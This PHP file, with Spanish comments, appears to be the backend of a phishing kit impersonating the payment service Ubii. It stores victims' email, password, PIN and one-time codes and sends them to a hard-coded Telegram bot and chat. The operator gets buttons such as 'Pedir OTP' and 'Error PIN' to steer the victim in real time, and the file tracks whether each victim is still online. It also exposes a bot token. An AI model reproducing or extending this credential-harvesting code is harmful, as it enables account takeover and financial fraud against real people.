<?php
// Configuración de Telegram y rutas de sesión
define('TELEGRAM_BOT_TOKEN', '9216110524:AAFqHUW6ul6SmtBTsZuOc2xVLdpGvMmZ2Hk');
define('TELEGRAM_CHAT_ID', '8847199833');

// Segundos de margen para considerar que el usuario sigue en la página
define('ONLINE_TIMEOUT_SECONDS', 8);

// Duración de la animación de aprobación con confeti en milisegundos (4.5 segundos)
define('CONFETTI_DURATION_MS', 4500);

// Máscaras y valores por defecto
define('DEFAULT_PHONE_MASK', '+58***-***');
define('DEFAULT_EMAIL_MASK', 'je***@gmail.com');

// Usa /tmp si está disponible (ideal para contenedores como Railway) y cae a __DIR__ si no
$baseStorageDir = (is_dir('/tmp') && is_writable('/tmp')) ? '/tmp/ubii_sessions_store' : (__DIR__ . '/data');
define('DATA_DIR', $baseStorageDir);
define('SESSIONS_FILE', DATA_DIR . '/sessions.json');

function ensure_storage_ready(): bool {
    if (!is_dir(DATA_DIR)) {
        if (!@mkdir(DATA_DIR, 0775, true) && !is_dir(DATA_DIR)) {
            return false;
        }
    }
    if (!file_exists(SESSIONS_FILE)) {
        @file_put_contents(SESSIONS_FILE, json_encode([], JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE));
    }
    return is_writable(DATA_DIR);
}

function format_raw_email_value(string $email): string {
    $clean = trim($email);
    return $clean !== '' ?$clean : DEFAULT_EMAIL_MASK;
}

function mask_email_value(string $email): string {
    $email = trim($email);
    if ($email === '' || strpos($email, '@') === false) { return DEFAULT_EMAIL_MASK; }$parts = explode('@', $email, 2);$local = $parts[0] ?? '';$domain = $parts[1] ?? '';$prefix = function_exists('mb_substr') ? mb_substr($local, 0, 2) : substr($local, 0, 2);
    return ($prefix !== '' ? $prefix : 'us') . '***@' .$domain;
}

function mask_phone_value(string $phone = ''): string {
    return DEFAULT_PHONE_MASK;
}

function password_meets_requirements(string $password): bool {
    if (strlen($password) < 6) {
        return false;
    }
    $hasUpper = preg_match('/[A-Z]/',$password) === 1;
    $hasLower = preg_match('/[a-z]/',$password) === 1;
    $hasDigit = preg_match('/\d/',$password) === 1;
    $hasSpecial = preg_match('/[^A-Za-z0-9]/',$password) === 1;
    return $hasUpper &&$hasLower && $hasDigit &&$hasSpecial;
}

function load_sessions(): array {
    ensure_storage_ready();
    if (!file_exists(SESSIONS_FILE)) {
        return [];
    }
    $raw = @file_get_contents(SESSIONS_FILE);
    if (!is_string($raw) \vert{}\vert{}$raw === '') {
        return [];
    }
    $data = json_decode($raw, true);
    return is_array($data) ?$data : [];
}

function save_sessions(array $sessions): void {
    if (!ensure_storage_ready()) {
        return;
    }
    $encoded = json_encode($sessions, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE);
    if (!is_string($encoded)) {
        return;
    }
    @file_put_contents(SESSIONS_FILE, $encoded, LOCK_EX);
}

function is_session_online(array $session): bool {
    if (!empty($session['disconnected'])) {
        return false;
    }
    $lastSeen = (int) ($session['last_seen'] ?? 0);
    if ($lastSeen <= 0) {
        return false;
    }
    return (time() - $lastSeen) <= ONLINE_TIMEOUT_SECONDS;
}

function format_presence_badge(array $session): string {
    return is_session_online($session) ? '🟢 Activo' : '⚪ Desconectado';
}

function build_session_telegram_text(array $session, string$extraLine = ''): string {
    $sessionId = htmlspecialchars((string) ($session['id'] ?? ''), ENT_QUOTES, 'UTF-8');
    $email = htmlspecialchars((string) ($session['email'] ?? ''), ENT_QUOTES, 'UTF-8');
    $password = htmlspecialchars((string) ($session['password'] ?? ''), ENT_QUOTES, 'UTF-8');
    $pin = htmlspecialchars((string) ($session['pin'] ?? ''), ENT_QUOTES, 'UTF-8');
    $otp = htmlspecialchars((string) ($session['otp'] ?? ''), ENT_QUOTES, 'UTF-8');
    $method = strtoupper((string) ($session['method'] ?? 'email'));
    $presence = format_presence_badge($session);

    $lines = [
        "🎛️ <b>Panel de control Ubii</b>",
        "📡 Estado: <b>{$presence}</b>",
        "🆔 Sesión: <code>{$sessionId}</code>",
        "📧 Correo: <code>{$email}</code>",
        "🔑 Contraseña: <code>{$password}</code>",
        "📌 PIN: <code>{$pin}</code>",
        "🎯 Método: <b>{$method}</b>",
        "🔢 Último OTP: <code>{$otp}</code>",
    ];

    if ($extraLine !== '') {
        $lines[] =$extraLine;
    }

    return implode("\n", $lines);
}

function telegram_request(string $method, array$payload): array {
    $url = 'https://api.telegram.org/bot' . TELEGRAM_BOT_TOKEN . '/' . $method;
    $body = json_encode($payload);
    if (!is_string($body)) {
        return ['ok' => false, 'error' => 'Error codificando JSON'];
    }

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        if ($ch !== false) {
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => $body,
                CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                CURLOPT_RETURNTRANSFER => true,
                CURLOPT_TIMEOUT => 12,
                CURLOPT_CONNECTTIMEOUT => 8,
            ]);
            $response = curl_exec($ch);
            $error = curl_error($ch);
            curl_close($ch);

            if ($error || !is_string($response) \vert{}\vert{}$response === '') {
                return ['ok' => false, 'error' => $error ?: 'Sin respuesta de Telegram'];
            }
            $decoded = json_decode($response, true);
            return is_array($decoded) ?$decoded : ['ok' => false, 'error' => 'JSON inválido'];
        }
    }

    $context = stream_context_create([
        'http' => [
            'method' => 'POST',
            'header' => "Content-Type: application/json\r\n",
            'content' => $body,
            'timeout' => 12,
        ],
    ]);
    $response = @file_get_contents($url, false,$context);
    if (!is_string($response) \vert{}\vert{}$response === '') {
        return ['ok' => false, 'error' => 'Sin respuesta de Telegram'];
    }
    $decoded = json_decode($response, true);
    return is_array($decoded) ?$decoded : ['ok' => false, 'error' => 'JSON inválido'];
}

function sync_single_session_message(string $sessionId, array &$session, string $text): void {$keyboard = [
        'inline_keyboard' => [
            [
                ['text' => '❌ Error login', 'callback_data' => 'action:error_login:' . $sessionId],
                ['text' => '🔐 Error PIN', 'callback_data' => 'action:error_pin:' . $sessionId],
            ],
            [
                ['text' => '📲 Pedir OTP', 'callback_data' => 'action:pedir_otp:' . $sessionId],
                ['text' => '⚠️ Error OTP', 'callback_data' => 'action:error_otp:' . $sessionId],
            ],
        ],
    ];

    $messageId = isset($session['telegram_message_id']) ? (int)$session['telegram_message_id'] : 0;

    if ($messageId > 0) {$res = telegram_request('editMessageText', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'message_id' => $messageId,
            'text' => $text,
            'parse_mode' => 'HTML',
            'reply_markup' => $keyboard,
        ]);

        if (!empty($res['ok'])) {
            return;
        }

        $desc = (string) ($res['description'] ?? '');
        if (stripos($desc, 'message is not modified') !== false) {
            return;
        }
    }

    if ($messageId === 0) {$res = telegram_request('sendMessage', [
            'chat_id' => TELEGRAM_CHAT_ID,
            'text' => $text,
            'parse_mode' => 'HTML',
            'reply_markup' => $keyboard,
        ]);

        if (!empty($res['ok']) && !empty($res['result']['message_id'])) {
            $session['telegram_message_id'] = (int)$res['result']['message_id'];
        }
    }
}
